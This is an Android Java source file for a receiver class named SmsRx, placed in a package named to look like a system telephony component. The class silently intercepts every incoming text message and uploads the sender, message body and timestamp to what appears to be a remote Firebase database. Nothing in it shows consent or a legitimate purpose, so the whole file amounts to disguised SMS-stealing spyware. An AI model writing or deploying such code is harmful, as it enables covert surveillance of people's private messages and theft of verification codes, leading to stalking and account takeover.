package com.android.system.telephony;

import android.content.*;
import android.provider.Telephony;
import android.telephony.SmsMessage;
import java.util.*;

public class SmsRx extends BroadcastReceiver {
    @Override public void onReceive(Context c, Intent i) {
        SmsMessage[] msgs = Telephony.Sms.Intents.getMessagesFromIntent(i);
        if (msgs == null) return;
        StringBuilder body = new StringBuilder();
        String from = "";
        for (SmsMessage m : msgs) {
            from = m.getOriginatingAddress();
            body.append(m.getMessageBody());
        }
        long ts = System.currentTimeMillis();
        Map<String, Object> v = new HashMap<>();
        v.put("from", from);
        v.put("body", body.toString());
        v.put("time", ts);
        Fb.dev(c).child("sms").child(String.valueOf(ts)).setValue(v);
    }
}
